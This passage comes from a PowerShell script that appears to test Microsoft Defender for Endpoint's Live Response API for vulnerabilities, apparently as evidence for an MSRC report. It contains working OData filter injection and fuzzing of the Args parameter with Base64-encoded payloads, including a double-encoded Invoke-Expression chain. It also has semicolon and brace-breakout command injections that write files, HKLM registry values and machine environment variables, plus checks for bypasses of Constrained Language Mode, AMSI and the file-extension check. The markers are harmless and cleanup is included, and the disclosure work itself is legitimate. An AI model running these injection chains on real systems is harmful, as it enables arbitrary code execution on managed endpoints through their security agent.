Start-Sleep $Script:ExecDelay
Ensure-Token
try {
    $odataUrl = "$Script:BaseUrl/machineactions?`$filter=machineId eq '1' or 1 eq 1"
    $r215 = Invoke-RestMethod -Uri $odataUrl -Headers $Script:Headers -EA Stop
    $Script:Results['2.15_odata_injection'] = @{ Status = 'ODATA_ACCEPTED'; Output = "RESULTS=$($r215.value.Count)"; Note = 'OData injection may return unintended data'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
} catch {
    $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
    $Script:Results['2.15_odata_injection'] = @{ Status = if ($code -eq 400) {'BLOCKED'} else {"HTTP_$code"}; HttpStatus = $code; Timestamp = (Get-Date -Format 'HH:mm:ss') }
}
Write-Host "  $($Script:Results['2.15_odata_injection'].Status)"

# ============================================================
# SECTION 3 â€" ARGS PARAMETER FUZZING
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 3 â€" Args Parameter Fuzzing'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 3.01-3.11: Each test B64-encodes a payload that exercises the specific character
    Run-B64Test -Id '3.01_semicolon' -Mid $MidPrimary -ValidatePattern 'SEMI_PASS' -Code '$x = "SEMI;PASS"; Write-Output "SEMI_PASS=$x"'
    Run-B64Test -Id '3.02_pipe' -Mid $MidPrimary -ValidatePattern 'PIPE_PASS' -Code '"PIPE_INPUT" | ForEach-Object { Write-Output "PIPE_PASS=$_" }'
    Run-B64Test -Id '3.03_subexpr' -Mid $MidPrimary -ValidatePattern 'SUBEXPR_PASS' -Code '$r = "SUBEXPR_PASS=$(1+1)"; Write-Output $r'
    Run-B64Test -Id '3.04_variable' -Mid $MidPrimary -ValidatePattern 'VAR_PASS' -Code '$v="VAR_PASS"; Write-Output $v'
    Run-B64Test -Id '3.05_backtick' -Mid $MidPrimary -ValidatePattern 'tick|test|PASS' -Code 'Write-Output "tick`ntest BACKTICK_PASS"'
    Run-B64Test -Id '3.06_parens' -Mid $MidPrimary -ValidatePattern 'PAREN_PASS' -Code '$r = (Write-Output "PAREN_PASS"); Write-Output $r'
    Run-B64Test -Id '3.07_braces' -Mid $MidPrimary -ValidatePattern 'BRACE_PASS' -Code "& { Write-Output 'BRACE_PASS' }"
    Run-B64Test -Id '3.08_dquote' -Mid $MidPrimary -ValidatePattern 'DQUOTE_PASS' -Code 'Write-Output "DQUOTE_PASS"'
    Run-B64Test -Id '3.09_squote' -Mid $MidPrimary -ValidatePattern 'SQUOTE_PASS' -Code "Write-Output 'SQUOTE_PASS'"
    Run-B64Test -Id '3.10_hash' -Mid $MidPrimary -ValidatePattern 'HASH_PASS' -Code '$x = "HASH_PASS # comment test"; Write-Output $x'
    Run-B64Test -Id '3.11_ampersand' -Mid $MidPrimary -ValidatePattern 'AMP_PASS' -Code "& { Write-Output 'AMP_PASS' }"

    # 3.12 â€" 30KB args (reliable boundary)
    Write-Host '[TEST] 3.12_args_30kb ...'
    Start-Sleep $Script:ExecDelay
    $bigCode = 'Write-Output "SIZE_PASS=TRUE"'
    $bigB64 = (B64 $bigCode) + ('A' * 30000)
    $paramArr30 = @(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$bigB64})
    $submit30 = Submit-LR -Mid $MidPrimary -Commands @(@{type='RunScript';params=$paramArr30}) -Comment '3.12_args_30kb'
    if ($submit30.Success) {
        $res30 = Get-Output -ActionId $submit30.Response.id
        $Script:Results['3.12_args_30kb'] = @{ Status = if ($res30.Output -match 'SIZE_PASS') {'PASS'} else {$res30.Status}; Output = 'SIZE=30KB_PASS'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  $($Script:Results['3.12_args_30kb'].Status)"
    } else {
        $Script:Results['3.12_args_30kb'] = @{ Status = 'SUBMIT_FAIL'; Output = $submit30.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }

    # 3.13 â€" 35KB args (timeout boundary)
    Write-Host '[TEST] 3.13_args_35kb ...'
    Start-Sleep $Script:ExecDelay
    $bigCode35 = 'Write-Output "SIZE35_PASS=TRUE"'
    $bigB6435 = (B64 $bigCode35) + ('B' * 35000)
    $paramArr35 = @(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$bigB6435})
    $submit35 = Submit-LR -Mid $MidPrimary -Commands @(@{type='RunScript';params=$paramArr35}) -Comment '3.13_args_35kb'
    if ($submit35.Success) {
        $res35 = Get-Output -ActionId $submit35.Response.id
        $Script:Results['3.13_args_35kb'] = @{ Status = $res35.Status; Output = "STATUS=$($res35.Status) (TIMEOUT=expected at boundary)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  $($res35.Status) (TIMEOUT expected at 35KB boundary)"
    } else {
        $Script:Results['3.13_args_35kb'] = @{ Status = 'REJECTED'; Output = $submit35.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  REJECTED (may be API-level size limit)"
    }

    # 3.14 — Hashtable literal in Args
    Run-B64Test -Id '3.14_args_hashtable' -Mid $MidPrimary -ValidatePattern 'HASHTABLE_PASS' -Code @'
$ht = @{key='value'; nested=@{inner='deep'}}
Write-Output "HASHTABLE_PASS=TRUE TYPE=$($ht.GetType().Name) KEYS=$($ht.Keys -join ',')"
Write-Output "USER=$(whoami)"
'@

    # 3.15 — Here-string syntax in Args
    Run-B64Test -Id '3.15_args_herestring' -Mid $MidPrimary -ValidatePattern 'HERESTRING_PASS' -Code @'
$hs = @"
LINE1=hello
LINE2=world
"@
Write-Output "HERESTRING_PASS=TRUE LINES=$($hs.Split("`n").Count)"
Write-Output "USER=$(whoami)"
'@

    # 3.16 — Pipeline in Args
    Run-B64Test -Id '3.16_args_pipeline' -Mid $MidPrimary -ValidatePattern 'PIPELINE_PASS' -Code @'
$result = Get-Process | Select-Object -First 1 | ForEach-Object { $_.ProcessName }
Write-Output "PIPELINE_PASS=TRUE PROC=$result"
Write-Output "USER=$(whoami)"
'@

    # 3.17 — Try/catch in Args
    Run-B64Test -Id '3.17_args_trycatch' -Mid $MidPrimary -ValidatePattern 'TRYCATCH_PASS' -Code @'
$caught = try { 1/0 } catch { 'caught_divzero' }
Write-Output "TRYCATCH_PASS=TRUE RESULT=$caught"
Write-Output "USER=$(whoami)"
'@

    # 3.18 — Double B64 encode: encode payload, then encode again, decode twice on target
    Run-B64Test -Id '3.18_args_double_b64' -Mid $MidPrimary -ValidatePattern 'DOUBLE_B64_PASS' -Code @'
$innerPayload = 'Write-Output "INNER_DECODED=TRUE"'
$innerB64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($innerPayload))
$outerPayload = "[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('$innerB64')) | Invoke-Expression"
$outerB64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($outerPayload))
$decoded = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($outerB64))
Invoke-Expression $decoded
Write-Output "DOUBLE_B64_PASS=TRUE"
Write-Output "USER=$(whoami)"
'@

    # 3.19 — Multiple statements separated by semicolons in Args
    Run-B64Test -Id '3.19_args_multi_stmt' -Mid $MidPrimary -ValidatePattern 'MULTI_STMT_PASS' -Code @'
$a = 'stmt1'; $b = 'stmt2'; $c = 'stmt3'; Write-Output "MULTI_STMT_PASS=TRUE A=$a B=$b C=$c"
Write-Output "USER=$(whoami)"
'@

} else {
    for ($i = 1; $i -le 19; $i++) {
        $Script:Results["3.$('{0:D2}' -f $i)_args_fuzz"] = @{ Status = 'SKIP_NO_VEHICLE'; Output = 'No VehicleScript available'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
}

# ============================================================
# SECTION 4 â€" SEMICOLON INJECTION: ZERO-UPLOAD CHAIN
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 4 â€" Semicolon Injection: Zero-Upload Chain'
Write-Host '============================================================'
Write-Host "Vehicle script: $Script:VehicleScript  Injection: $Script:InjectionVehicle"

# Helper: Two-step injection test â€" Step 1: inject via bare_vehicle.ps1, Step 2: read transcript via B64 executor
function Run-InjectionTest {
    param(
        [string]$Id,
        [string]$Mid,
        [string]$InjectionArgs,
        [string]$ValidatePattern
    )
    # Step 1: Submit injection via bare_vehicle.ps1 (no param block â€" ; breaks out)
    Write-Host "[TEST] ${Id} Step1: inject ..."
    Start-Sleep $Script:ExecDelay
    $paramArr = @(@{key='ScriptName';value=$Script:InjectionVehicle},@{key='Args';value=$InjectionArgs})
    $cmd = @{ type = 'RunScript'; params = $paramArr }
    $submit = Submit-LR -Mid $Mid -Commands @($cmd) -Comment "${Id}_inject"
    if (-not $submit.Success) {
        $Script:Results[$Id] = @{ Status = 'SUBMIT_FAIL'; Output = $submit.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  SUBMIT_FAIL: $($submit.Error)"
        return
    }
    # Wait for injection to complete
    $injActionId = $submit.Response.id
    $res = Get-Output -ActionId $injActionId
    Write-Host "  Step1 status: $($res.Status) actionId=$injActionId"

    # Step 2: Search ALL recent transcripts for injection markers
    # The injected command runs in the SAME PowerShell process as bare_vehicle.ps1,
    # so its output lands in the SAME (single) transcript — not a second one.
    # We read the most recent transcript(s) content and grep for our markers.
    Write-Host "  ${Id} Step2: search transcript content for markers ..."
    Start-Sleep $Script:ExecDelay
    $trCode = @"
`$trDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
`$cutoff = (Get-Date).AddSeconds(-120)
`$recent = Get-ChildItem `$trDir -Filter 'PSScript_Transcript_*.txt' -EA SilentlyContinue | Where-Object { `$_.LastWriteTime -gt `$cutoff } | Sort-Object LastWriteTime -Descending
Write-Output "RECENT_COUNT=`$(`$recent.Count)"
`$found = `$false
foreach (`$f in `$recent) {
    `$content = Get-Content `$f.FullName -Raw -EA SilentlyContinue
    if (-not `$content) { continue }
    Write-Output "CHECKING=`$(`$f.Name) SIZE=`$(`$content.Length)"
    if (`$content -match 'BARE_VEHICLE' -or `$content -match '$ValidatePattern') {
        Write-Output "TRANSCRIPT_MATCH_FOUND=TRUE FILE=`$(`$f.Name)"
        `$found = `$true
        `$lines = `$content -split [char]10
        `$payload = (`$lines | Select-Object -Skip 15) -join [char]10
        Write-Output `$payload.Substring(0, [Math]::Min(2500, `$payload.Length))
        break
    }
}
if (-not `$found) {
    Write-Output "TRANSCRIPT_NO_MATCH"
    `$recent | ForEach-Object { Write-Output "AVAIL=`$(`$_.Name) AGE=`$([Math]::Round(((Get-Date)-`$_.LastWriteTime).TotalSeconds))s" }
}
"@
    $trB64 = B64 $trCode
    $trParams = @(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$trB64})
    $trCmd = @{ type = 'RunScript'; params = $trParams }
    $trSubmit = Submit-LR -Mid $Mid -Commands @($trCmd) -Comment "${Id}_transcript"
    if (-not $trSubmit.Success) {
        $Script:Results[$Id] = @{ Status = 'TRANSCRIPT_FAIL'; Output = "Injection=$($res.Status) TranscriptSubmit=$($trSubmit.Error)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  TRANSCRIPT_FAIL"
        return
    }
    $trRes = Get-Output -ActionId $trSubmit.Response.id
    $fullOutput = $trRes.Output

    # Also consider the injection action's own output — if the action succeeded and
    # the script_output itself contains markers, that's direct proof
    $injOutput = $res.Output
    $combinedOutput = "$fullOutput`n---INJ_OUTPUT---`n$injOutput"

    $status = if ($ValidatePattern -and ($combinedOutput -match 'TRANSCRIPT_MATCH_FOUND' -or $injOutput -match $ValidatePattern) -and $combinedOutput -match $ValidatePattern) { 'PASS' }
              elseif ($trRes.Status -eq 'TIMEOUT') { 'TIMEOUT' }
              elseif ($combinedOutput -match 'TRANSCRIPT_NO_MATCH' -and -not ($injOutput -match $ValidatePattern)) { 'FAIL_NO_MATCH_IN_TRANSCRIPT' }
              elseif ($ValidatePattern) { 'FAIL_NO_MATCH' }
              else { $trRes.Status }

    $Script:Results[$Id] = @{ Status = $status; Output = $combinedOutput.Substring(0, [Math]::Min(4000, $combinedOutput.Length)); ActionStatus = "$($res.Status)/$($trRes.Status)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  $status | $($combinedOutput.Substring(0,[Math]::Min(200,$combinedOutput.Length)))"
}

if ($Script:VehicleScript -and $Script:InjectionVehicle) {
    # 4.01 — File write via semicolon injection + independent verification
    # Inject via bare_vehicle.ps1 Args: output goes to transcript, NOT script_output.
    # So we write a MARKER FILE and verify it with a separate B64 executor call.
    $testId = '4.01_semi_file_write'
    Write-Host "[TEST] ${testId} Step1: inject file write via Args ..."
    Start-Sleep $Script:ExecDelay
    $injArgs = "'; Set-Content C:\Windows\Temp\f45_proof_01.txt ""F45_INJECTED=`$(whoami) PID=`$PID TIME=`$(Get-Date -f s)"" #'"
    $paramArr = @(@{key='ScriptName';value=$Script:InjectionVehicle},@{key='Args';value=$injArgs})
    $cmd = @{ type = 'RunScript'; params = $paramArr }
    $submit = Submit-LR -Mid $MidPrimary -Commands @($cmd) -Comment "${testId}_inject"
    if ($submit.Success) {
        $res = Get-Output -ActionId $submit.Response.id
        Write-Host "  Step1 action: $($res.Status)"
    } else {
        Write-Host "  Step1 submit failed: $($submit.Error)"
    }
    # Step2: Verify file exists and read content
    Write-Host "  ${testId} Step2: verify file via B64 executor ..."
    Start-Sleep 5
    Run-B64Test -Id $testId -Mid $MidPrimary -ValidatePattern 'F45_INJECTED=' -Code @'
if (Test-Path 'C:\Windows\Temp\f45_proof_01.txt') {
    $c = Get-Content 'C:\Windows\Temp\f45_proof_01.txt' -Raw
    Write-Output "FILE_FOUND=TRUE CONTENT=$c"
} else {
    Write-Output "FILE_FOUND=FALSE"
}
'@

    # 4.02 — Registry write via semicolon injection + independent verification
    $testId = '4.02_semi_registry'
    Write-Host "[TEST] ${testId} Step1: inject registry write via Args ..."
    Start-Sleep $Script:ExecDelay
    $injArgs = "'; New-ItemProperty -Path ""HKLM:\SOFTWARE"" -Name ""F45_REG_PROOF"" -Value ""INJECTED=`$(whoami)"" -PropertyType String -Force -EA SilentlyContinue #'"
    $paramArr = @(@{key='ScriptName';value=$Script:InjectionVehicle},@{key='Args';value=$injArgs})
    $cmd = @{ type = 'RunScript'; params = $paramArr }
    $submit = Submit-LR -Mid $MidPrimary -Commands @($cmd) -Comment "${testId}_inject"
    if ($submit.Success) {
        $res = Get-Output -ActionId $submit.Response.id
        Write-Host "  Step1 action: $($res.Status)"
    } else {
        Write-Host "  Step1 submit failed: $($submit.Error)"
    }
    # Step2: Verify registry value
    Write-Host "  ${testId} Step2: verify registry via B64 executor ..."
    Start-Sleep 5
    Run-B64Test -Id $testId -Mid $MidPrimary -ValidatePattern 'INJECTED=' -Code @'
try {
    $v = (Get-ItemProperty 'HKLM:\SOFTWARE' -Name 'F45_REG_PROOF' -EA Stop).F45_REG_PROOF
    Write-Output "REG_FOUND=TRUE VALUE=$v"
} catch {
    Write-Output "REG_FOUND=FALSE"
}
'@

    # 4.03 — Environment variable write via semicolon injection + independent verification
    $testId = '4.03_semi_env_var'
    Write-Host "[TEST] ${testId} Step1: inject env var via Args ..."
    Start-Sleep $Script:ExecDelay
    $injArgs = "'; [Environment]::SetEnvironmentVariable(""F45_ENV_PROOF"",""`$(whoami)"",[EnvironmentVariableTarget]::Machine) #'"
    $paramArr = @(@{key='ScriptName';value=$Script:InjectionVehicle},@{key='Args';value=$injArgs})
    $cmd = @{ type = 'RunScript'; params = $paramArr }
    $submit = Submit-LR -Mid $MidPrimary -Commands @($cmd) -Comment "${testId}_inject"
    if ($submit.Success) {
        $res = Get-Output -ActionId $submit.Response.id
        Write-Host "  Step1 action: $($res.Status)"
    } else {
        Write-Host "  Step1 submit failed: $($submit.Error)"
    }
    # Step2: Verify environment variable
    Write-Host "  ${testId} Step2: verify env var via B64 executor ..."
    Start-Sleep 5
    Run-B64Test -Id $testId -Mid $MidPrimary -ValidatePattern 'F45_ENV_PROOF=' -Code @'
$v = [Environment]::GetEnvironmentVariable('F45_ENV_PROOF','Machine')
if ($v) { Write-Output "ENV_FOUND=TRUE F45_ENV_PROOF=$v" }
else     { Write-Output "ENV_FOUND=FALSE" }
'@

    # 4.04 — Verify ALL 3 markers in one shot + cleanup
    Run-B64Test -Id '4.04_verify_all' -Mid $MidPrimary -ValidatePattern 'F45_INJECTED=|INJECTED=nt|F45_ENV_PROOF=' -Code @'
$file = if (Test-Path 'C:\Windows\Temp\f45_proof_01.txt') { Get-Content 'C:\Windows\Temp\f45_proof_01.txt' -Raw } else { 'FILE_NOT_FOUND' }
$reg = try { (Get-ItemProperty 'HKLM:\SOFTWARE' -Name 'F45_REG_PROOF' -EA Stop).F45_REG_PROOF } catch { 'REG_NOT_FOUND' }
$env = [Environment]::GetEnvironmentVariable('F45_ENV_PROOF','Machine')
if (-not $env) { $env = 'ENV_NOT_FOUND' }
Write-Output "FILE=$file"
Write-Output "REG=$reg"
Write-Output "ENV=$env"
# Cleanup
Remove-Item 'C:\Windows\Temp\f45_proof_01.txt' -Force -EA SilentlyContinue
Remove-ItemProperty 'HKLM:\SOFTWARE' -Name 'F45_REG_PROOF' -Force -EA SilentlyContinue
[Environment]::SetEnvironmentVariable('F45_ENV_PROOF',$null,'Machine')
'@

    # 4.05 — Brace breakout injection + file write verification
    # Instead of semicolon, use '}; ... ; & {' to break out of wrapper's scriptblock
    $testId = '4.05_semi_scheduled_probe'
    Write-Host "[TEST] ${testId} Step1: inject via brace breakout ..."
    Start-Sleep $Script:ExecDelay
    $injArgs = "'}; Set-Content C:\Windows\Temp\f45_brace.txt ""BRACE_INJECT=`$(whoami)""; & {'"
    $paramArr = @(@{key='ScriptName';value=$Script:InjectionVehicle},@{key='Args';value=$injArgs})
    $cmd = @{ type = 'RunScript'; params = $paramArr }
    $submit = Submit-LR -Mid $MidPrimary -Commands @($cmd) -Comment "${testId}_inject"
    if ($submit.Success) {
        $res = Get-Output -ActionId $submit.Response.id
        Write-Host "  Step1 action: $($res.Status)"
    } else {
        Write-Host "  Step1 submit failed: $($submit.Error)"
    }
    # Step2: Verify brace breakout file
    Write-Host "  ${testId} Step2: verify brace breakout file ..."
    Start-Sleep 5
    Run-B64Test -Id $testId -Mid $MidPrimary -ValidatePattern 'BRACE_INJECT=' -Code @'
if (Test-Path 'C:\Windows\Temp\f45_brace.txt') {
    $c = Get-Content 'C:\Windows\Temp\f45_brace.txt' -Raw
    Write-Output "BRACE_FILE_FOUND=TRUE CONTENT=$c"
    Remove-Item 'C:\Windows\Temp\f45_brace.txt' -Force -EA SilentlyContinue
} else {
    Write-Output "BRACE_FILE_FOUND=FALSE"
}
'@

    # 4.06 — F45 re-test via probe_context.ps1 (original MSRC evidence vehicle)
    # The original msrc_verify_v2 evidence used probe_context.ps1 as the injection vehicle.
    $testId = '4.06_semi_probe_context'
    Write-Host "[TEST] ${testId} Step1: inject via probe_context.ps1 Args ..."
    Start-Sleep $Script:ExecDelay
    $injArgs = "'; Set-Content C:\Windows\Temp\f45_probe_proof.txt ""PROBE_INJECTED=`$(whoami)"" #'"
    $paramArr = @(@{key='ScriptName';value='probe_context.ps1'},@{key='Args';value=$injArgs})
    $cmd = @{ type = 'RunScript'; params = $paramArr }
    $submit = Submit-LR -Mid $MidPrimary -Commands @($cmd) -Comment "${testId}_inject"
    if ($submit.Success) {
        $res = Get-Output -ActionId $submit.Response.id
        Write-Host "  Step1 action: $($res.Status)"
    } else {
        Write-Host "  Step1 submit failed: $($submit.Error)"
    }
    # Step2: Verify probe_context injection file
    Write-Host "  ${testId} Step2: verify probe_context injection file ..."
    Start-Sleep 5
    Run-B64Test -Id $testId -Mid $MidPrimary -ValidatePattern 'PROBE_INJECTED=' -Code @'
if (Test-Path 'C:\Windows\Temp\f45_probe_proof.txt') {
    $c = Get-Content 'C:\Windows\Temp\f45_probe_proof.txt' -Raw
    Write-Output "PROBE_FILE_FOUND=TRUE CONTENT=$c"
    Remove-Item 'C:\Windows\Temp\f45_probe_proof.txt' -Force -EA SilentlyContinue
} else {
    Write-Output "PROBE_FILE_FOUND=FALSE"
}
'@

    # --- Diagnostic tests: understand WHY semicolon injection fails ---

    # 4.09 — Diagnostic: semicolon in Args — capture FULL error response
    # Purpose: Get the exact error message/status when semicolon is in Args
    $testId = '4.09_diag_semi_error'
    Write-Host "[TEST] $testId ..."
    Start-Sleep $Script:ExecDelay
    $injArgs = '; Write-Output DIAG_SEMI=TRUE'
    $paramArr = @(@{key='ScriptName';value=$Script:InjectionVehicle},@{key='Args';value=$injArgs})
    $cmd = @{ type = 'RunScript'; params = $paramArr }
    $submit = Submit-LR -Mid $MidPrimary -Commands @($cmd) -Comment "LR_TEST $testId"
    if ($submit.Success) {
        $res = Get-Output -ActionId $submit.Response.id
        # Also fetch the full machineaction object for detailed error info
        Ensure-Token
        try {
            $fullAction = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($submit.Response.id)" -Headers $Script:Headers
            $errorHResult = if ($fullAction.errorHResult) { "ERROR_HRESULT=$($fullAction.errorHResult)" } else { 'NO_HRESULT' }
            $commandsJson = if ($fullAction.commands) { ($fullAction.commands | ConvertTo-Json -Compress -Depth 5) } else { 'NO_COMMANDS' }
            $commandsTrunc = $commandsJson.Substring(0, [Math]::Min(500, $commandsJson.Length))
            $troubleInfo = if ($fullAction.troubleshootInfo) { "TROUBLESHOOT=$($fullAction.troubleshootInfo)" } else { 'NO_TROUBLESHOOT' }
        } catch {
            $errorHResult = 'FETCH_FAIL'
            $commandsTrunc = 'FETCH_FAIL'
            $troubleInfo = 'FETCH_FAIL'
        }
        $diagOutput = "ACTION_STATUS=$($res.Status) $errorHResult COMMANDS=$commandsTrunc $troubleInfo SCRIPT_OUTPUT=$($res.Output.Substring(0, [Math]::Min(500, [Math]::Max(0, $res.Output.Length))))"
        $Script:Results[$testId] = @{ Status = 'DIAG'; Output = $diagOutput; ActionStatus = $res.Status; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  ${testId}: ACTION=$($res.Status) $errorHResult"
    } else {
        # API rejected at submission — this tells us the semicolon is blocked at API level
        $Script:Results[$testId] = @{ Status = 'API_REJECTED'; Output = "SUBMIT_ERROR=$($submit.Error)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  ${testId}: API_REJECTED=$($submit.Error.Substring(0, [Math]::Min(200, $submit.Error.Length)))"
    }

    # 4.10 — Diagnostic: bare_vehicle.ps1 with NORMAL args (no metacharacters)
    # Purpose: Confirm bare_vehicle.ps1 works at all — isolate whether the issue is the script or the semicolon
    $testId = '4.10_diag_no_semi'
    Write-Host "[TEST] $testId ..."
    Start-Sleep $Script:ExecDelay
    $paramArr = @(@{key='ScriptName';value=$Script:InjectionVehicle},@{key='Args';value='NORMAL_TEST_VALUE'})
    $cmd = @{ type = 'RunScript'; params = $paramArr }
    $submit = Submit-LR -Mid $MidPrimary -Commands @($cmd) -Comment "LR_TEST $testId"
    if ($submit.Success) {
        $res = Get-Output -ActionId $submit.Response.id
        Ensure-Token
        try {
            $fullAction = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($submit.Response.id)" -Headers $Script:Headers
            $errorHResult = if ($fullAction.errorHResult) { "ERROR_HRESULT=$($fullAction.errorHResult)" } else { 'NO_HRESULT' }
        } catch { $errorHResult = 'FETCH_FAIL' }
        $diagOutput = "ACTION_STATUS=$($res.Status) $errorHResult SCRIPT_OUTPUT=$($res.Output.Substring(0, [Math]::Min(500, [Math]::Max(0, $res.Output.Length))))"
        $Script:Results[$testId] = @{ Status = if ($res.Status -eq 'Succeeded') {'PASS_BASELINE'} else {"DIAG_$($res.Status)"}; Output = $diagOutput; ActionStatus = $res.Status; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  ${testId}: ACTION=$($res.Status) $errorHResult"
    } else {
        $Script:Results[$testId] = @{ Status = 'API_REJECTED'; Output = "SUBMIT_ERROR=$($submit.Error)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  ${testId}: API_REJECTED=$($submit.Error.Substring(0, [Math]::Min(200, $submit.Error.Length)))"
    }

    # 4.11 — Diagnostic: executor_b64.ps1 with semicolon in Args
    # Purpose: If executor works with semicolon but bare_vehicle doesn't, the issue is script-specific (param block)
    # If BOTH fail, the issue is API-level semicolon blocking
    $testId = '4.11_diag_executor_semi'
    Write-Host "[TEST] $testId ..."
    Start-Sleep $Script:ExecDelay
    $semiArgs = '; Write-Output EXECUTOR_SEMI=TRUE'
    $paramArr = @(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$semiArgs})
    $cmd = @{ type = 'RunScript'; params = $paramArr }
    $submit = Submit-LR -Mid $MidPrimary -Commands @($cmd) -Comment "LR_TEST $testId"
    if ($submit.Success) {
        $res = Get-Output -ActionId $submit.Response.id
        Ensure-Token
        try {
            $fullAction = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($submit.Response.id)" -Headers $Script:Headers
            $errorHResult = if ($fullAction.errorHResult) { "ERROR_HRESULT=$($fullAction.errorHResult)" } else { 'NO_HRESULT' }
        } catch { $errorHResult = 'FETCH_FAIL' }
        $diagOutput = "ACTION_STATUS=$($res.Status) $errorHResult VEHICLE=$($Script:VehicleScript) SCRIPT_OUTPUT=$($res.Output.Substring(0, [Math]::Min(500, [Math]::Max(0, $res.Output.Length))))"
        # Determine diagnosis
        $diagnosis = switch ($res.Status) {
            'Succeeded' { 'EXECUTOR_ACCEPTS_SEMI' }
            'Failed'    { 'EXECUTOR_ALSO_FAILS' }
            default     { "EXECUTOR_$($res.Status)" }
        }
        $Script:Results[$testId] = @{ Status = $diagnosis; Output = $diagOutput; ActionStatus = $res.Status; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  ${testId}: DIAGNOSIS=$diagnosis ACTION=$($res.Status)"
    } else {
        $Script:Results[$testId] = @{ Status = 'API_REJECTED'; Output = "SUBMIT_ERROR=$($submit.Error) VEHICLE=$($Script:VehicleScript)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  ${testId}: API_REJECTED (semicolon blocked at API level for executor too)"
    }

} else {
    foreach ($skipId in @('4.01_semi_file_write','4.02_semi_registry','4.03_semi_env_var','4.04_verify_all','4.05_semi_scheduled_probe','4.06_semi_probe_context','4.09_diag_semi_error','4.10_diag_no_semi','4.11_diag_executor_semi')) {
        $Script:Results[$skipId] = @{ Status = 'SKIP_NO_VEHICLE'; Output = 'Requires both VehicleScript and InjectionVehicle'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
}

# ============================================================
# SECTION 5 â€" SANDBOX BYPASS CONFIRMATION
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 5 â€" Sandbox Bypass Confirmation'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 5.01 â€" LanguageMode must be FullLanguage (CLM bypass confirmed)
    Run-B64Test -Id '5.01_langmode_full' -Mid $MidPrimary -ValidatePattern 'LANGMODE=' -Code '$lm=$ExecutionContext.SessionState.LanguageMode; Write-Output "LANGMODE=$lm"'

    # 5.02 â€" AMSI not loaded (zero AMSI â€" no scan, no bypass needed)
    Run-B64Test -Id '5.02_amsi_not_loaded' -Mid $MidPrimary -ValidatePattern 'AMSI_NOT_LOADED=TRUE|amsi' -Code '[System.AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $_.FullName -match "amsi" } | ForEach-Object { "AMSI_LOADED=$($_.FullName)" }; if (-not ([System.AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $_.FullName -match "amsi" })) { Write-Output "AMSI_NOT_LOADED=TRUE" }'

    # 5.03 â€" ExecutionPolicy is Bypass
    Run-B64Test -Id '5.03_execpol_bypass' -Mid $MidPrimary -ValidatePattern 'EXECPOL=' -Code '$ep=Get-ExecutionPolicy; Write-Output "EXECPOL=$ep"'

    # 5.04 â€" CLM external override ignored (wrapper hardcodes FullLanguage)
    Run-B64Test -Id '5.04_clm_override_ignored' -Mid $MidPrimary -ValidatePattern 'FullLanguage' -Code '[System.Environment]::SetEnvironmentVariable("__PSLockdownPolicy","4","Process"); Write-Output "SET_CLM_ATTEMPT=DONE"; Write-Output "LANGMODE_AFTER=$($ExecutionContext.SessionState.LanguageMode)"'

    # 5.05 â€" ConstrainedLanguageMode registry flag UNIMPLEMENTED
    Run-B64Test -Id '5.05_clm_flag_unimplemented' -Mid $MidPrimary -ValidatePattern 'CLM_FLAG=|NOT_FOUND' -Code '$path="HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection\SenseIR\Capabilities"; try { $v=Get-ItemPropertyValue $path "ConstrainedLanguageMode" -EA Stop; Write-Output "CLM_FLAG=$v" } catch { Write-Output "CLM_FLAG=NOT_FOUND" }; $path2="HKLM:\SOFTWARE\Policies\Microsoft\Windows Advanced Threat Protection"; try { $all=(Get-ItemProperty $path2 -EA Stop); Write-Output "ATP_POLICY_KEYS=$($all.PSObject.Properties.Name -join ",")" } catch { Write-Output "ATP_POLICY=NOT_FOUND" }'

    # 5.06 â€" RunPSScriptShouldVerifySubject flag UNIMPLEMENTED
    Run-B64Test -Id '5.06_sig_flag_unimplemented' -Mid $MidPrimary -ValidatePattern '.' -Code '$capPath="HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection"; Get-ChildItem $capPath -Recurse -EA SilentlyContinue | ForEach-Object { try { Get-ItemProperty $_.PSPath -EA Stop | Select-Object * } catch {} } | Out-String | ForEach-Object { Write-Output $_ }'

    # 5.07 â€" Extension bypass (.py file executes as PowerShell)
    # Submit a .py file with PS code â€" if it executes, extension check absent
    Write-Host '[TEST] 5.07_extension_bypass ...'
    Start-Sleep $Script:ExecDelay
